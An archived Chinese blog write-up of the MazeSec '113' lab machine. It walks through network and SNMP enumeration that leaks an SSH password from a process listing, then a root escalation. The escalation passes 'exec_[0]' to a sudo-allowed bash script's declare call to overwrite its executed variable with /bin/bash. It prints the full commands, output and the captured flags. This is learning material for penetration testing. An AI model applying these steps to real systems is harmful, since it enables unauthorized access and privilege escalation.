---
title: 113[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_113
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 通过信息收集发现SNMP服务，从进程列表中获取 SSH 凭据登录，利用脚本中数组与变量名等效的绕过技巧提权获得 root 权限。
license: 版权归原作者所有
content_hash: sha256:750c2aaa1ca6f59e0e3d20132e0aab17d69b1188bcfbbf30b126587f1df24637
---

> **原文标题**：113[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_113>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

bash

```bash
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.228  08:00:27:82:5e:1a       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.228
7
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-18 05:13 EST
4Nmap scan report for 113 (192.168.31.228)
5Host is up (0.00099s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    Apache httpd 2.4.62 ((Debian))
14|_http-server-header: Apache/2.4.62 (Debian)
15|_http-title: 400 Bad Request
16MAC Address: 08:00:27:82:5E:1A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
17Device type: general purpose
18Running: Linux 4.X|5.X
19OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
20OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
21Network Distance: 1 hop
22Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
23
24TRACEROUTE
25HOP RTT     ADDRESS
261   0.99 ms 113 (192.168.31.228)
27
28OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
29Nmap done: 1 IP address (1 host up) scanned in 8.26 seconds
```

# 目录扫描

bash

```bash
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.228
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,php3,txt,bk,zip,tar,gz,html,bak,shtml
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 279]
19/index.html           (Status: 200) [Size: 796]
20/.php                 (Status: 403) [Size: 279]
21/.php                 (Status: 403) [Size: 279]
22/.html                (Status: 403) [Size: 279]
23/server-status        (Status: 403) [Size: 279]
24Progress: 2426160 / 2426171 (100.00%)
25===============================================================
26Finished
27===============================================================
```

80 端口没东西

# UDP 扫描

bash

```bash
1┌──(root㉿kali)-[~]
2└─# nmap -sU -T5 --min-rate 100 --max-rate 500 $IP
3Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-18 05:44 EST
4Warning: 192.168.31.228 giving up on port because retransmission cap hit (2).
5Nmap scan report for 113 (192.168.31.228)
6Host is up (0.0013s latency).
7Not shown: 983 open|filtered udp ports (no-response)
8PORT      STATE  SERVICE
9161/udp   open   snmp
10643/udp   closed sanity
111072/udp  closed cardax
121087/udp  closed cplscrambler-in
131090/udp  closed ff-fms
141782/udp  closed hp-hcip
151901/udp  closed fjicl-tep-a
163456/udp  closed IISrpc-or-vat
176004/udp  closed X11:4
186050/udp  closed x11
1919374/udp closed unknown
2036669/udp closed unknown
2142313/udp closed unknown
2242577/udp closed unknown
2342627/udp closed unknown
2451456/udp closed unknown
2551972/udp closed unknown
26MAC Address: 08:00:27:82:5E:1A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
27
28Nmap done: 1 IP address (1 host up) scanned in 11.24 seconds
```

发现 161 端口开着 snmp 服务

接下来检查 snmp 服务看看有没有泄露信息

bash

```bash
1┌──(root㉿kali)-[~]
2└─# snmp-check $IP
3snmp-check v1.9 - SNMP enumerator
4Copyright (c) 2005-2015 by Matteo Cantoni (www.nothink.org)
5
6[+] Try to connect to 192.168.31.228:161 using SNMPv1 and community 'public'
7
8[*] System information:
9
10  Host IP address               : 192.168.31.228
11  Hostname                      : 113
12  Description                   : Linux 113 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
13  Contact                       : root
14  Location                      : Unknown
15  Uptime snmp                   : 00:35:33.04
16  Uptime system                 : 00:35:19.11
17  System date                   : 2026-1-18 05:46:42.0
18
19[*] Network information:
20
21  IP forwarding enabled         : no
22  Default TTL                   : 64
23  TCP segments received         : 2607728
24  TCP segments sent             : 2596341
25  TCP segments retrans          : 6
26  Input datagrams               : 2623891
27  Delivered datagrams           : 2623891
28  Output datagrams              : 2596916
29
30[*] Network interfaces:
31
32  Interface                     : [ up ] lo
33  Id                            : 1
34  Mac Address                   : :::::
35  Type                          : softwareLoopback
36  Speed                         : 10 Mbps
37  MTU                           : 65536
38  In octets                     : 8184
39  Out octets                    : 8184
40
41  Interface                     : [ up ] Intel Corporation 82540EM Gigabit Ethernet Controller
42  Id                            : 2
43  Mac Address                   : 08:00:27:82:5e:1a
44  Type                          : ethernet-csmacd
45  Speed                         : 1000 Mbps
46  MTU                           : 1500
47  In octets                     : 417797211
48  Out octets                    : 1231871439
49
50
51[*] Network IP:
52
53  Id                    IP Address            Netmask               Broadcast
54  1                     127.0.0.1             255.0.0.0             0
55  2                     192.168.31.228        255.255.255.0         1
56
57[*] Routing information:
58
59  Destination           Next hop              Mask                  Metric
60  0.0.0.0               192.168.31.1          0.0.0.0               1
61  192.168.31.0          0.0.0.0               255.255.255.0         0
62
63[*] TCP connections and listening ports:
64
65  Local address         Local port            Remote address        Remote port           State
66  0.0.0.0               22                    0.0.0.0               0                     listen
67
68[*] Listening UDP ports:
69
70  Local address         Local port
71  0.0.0.0               68
72  0.0.0.0               161
73
74[*] Processes:
75
76  Id                    Status                Name                  Path                  Parameters
77...
78  352                   runnable              systemd-logind        /lib/systemd/systemd-logind
79  376                   runnable              sleep                 service --user welcome --password mMOq2WWONQiiY8TinSRF --host localhost --port 8080  infinity
80  385                   runnable              dhclient              /sbin/dhclient        -4 -v -i -pf /run/dhclient.enp0s3.pid -lf /var/lib/dhcp/dhclient.enp0s3.leases -I -df /var/lib/dhcp/dhclient6.enp0s3.leases enp0
81...
```

从进程列表中看到了 sleep 进程 PID 376 在 8080 端口开了个服务 `service --user welcome --password mMOq2WWONQiiY8TinSRF --host localhost --port 8080`，用户名 `welcome` 和密码 `mMOq2WWONQiiY8TinSRF`

试试看能不能拿来登录 ssh

bash

```bash
1┌──(root㉿kali)-[~]
2└─# ssh welcome@$IP -p 22
3The authenticity of host '192.168.31.228 (192.168.31.228)' can't be established.
4ED25519 key fingerprint is SHA256:O2iH79i8PgOwV/Kp8ekTYyGMG8iHT+YlWuYC85SbWSQ.
5This key is not known by any other names.
6Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
7Warning: Permanently added '192.168.31.228' (ED25519) to the list of known hosts.
8welcome@192.168.31.228's password:
9Linux 113 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
10
11The programs included with the Debian GNU/Linux system are free software;
12the exact distribution terms for each program are described in the
13individual files in /usr/share/doc/*/copyright.
14
15Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
16permitted by applicable law.
17Last login: Wed Jan 14 08:32:23 2026 from 192.168.3.94
18welcome@113:~$ id
19uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
20welcome@113:~$ ls -ah
21.  ..  .bash_history  .bash_logout  .bashrc  .profile  user.txt
22welcome@113:~$ cat user.txt
23flag{user-21539141ad1bc8ab9d26420aecb2415b}
```

# 提权

列出当前用户允许通过 sudo 执行的命令

bash

```bash
1welcome@113:~$ sudo -l
2Matching Defaults entries for welcome on 113:
3    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
4
5User welcome may run the following commands on 113:
6    (ALL) NOPASSWD: /opt/113.sh
```

查看 `/opt/113.sh` 的内容

bash

```bash
1welcome@113:~$ cat /opt/113.sh
2#!/bin/bash
3
4sandbox=$(mktemp -d)
5cd $sandbox
6
7if [ "$#" -ne 3 ];then
8        exit
9fi
10
11if [ "$3" != "mazesec" ]
12then
13        echo "\$3 must be mazesec"
14        exit
15else
16        /bin/cp /usr/bin/mazesec $sandbox
17        exec_="$sandbox/mazesec"
18fi
19
20if [ "$1" = "exec_" ];then
21        exit
22fi
23
24declare -- "$1"="$2"
25$exec_
```

最后这几行存在漏洞：

bash

```bash
1if [ "$1" = "exec_" ];then
2        exit
3fi
4
5declare -- "$1"="$2"
6$exec_
```

脚本逻辑是：

1. 定义变量 `exec_` 指向脚本 `$sandbox/mazesec`
2. 禁止将第一个参数 `$1` 命名为 `exec_`
3. 使用 `declare` 动态声明变量，将 `$2` 赋值给名为 `$1` 的变量
4. 执行 `$exec_`

目标是覆盖 `exec_` 变量，将其改为 `/bin/bash`，从而拿到 root shell

虽然脚本显式禁止了 `$1` 等于 `"exec_"`，但是 bash 中变量和数组的第 0 个元素是等价的，也就是说 `exec_` 等同于 `exec_[0]`

但是字符串比较时 `"exec_[0]"` 不等于 `"exec_"`

因此可以传递 `exec_[0]` 作为变量名来绕过 `if` 检查，利用 `declare` 覆盖 `exec_` 变量的值

bash

```bash
1welcome@113:~$ sudo /opt/113.sh "exec_[0]" "/bin/bash" "mazesec"
2root@113:/tmp/tmp.NFoFntObm4# id
3uid=0(root) gid=0(root) groups=0(root)
4root@113:/tmp/tmp.NFoFntObm4# cd /root
5root@113:~# ls -ah
6.  ..  113rootpass.txt  .bash_history  .bashrc  .cache  .gnupg  .local  .profile  root.txt  .ssh  .viminfo
7root@113:~# cat root.txt
8flag{root-9f283fe2f6363f99f80ed7f3f3c3cb19}
```
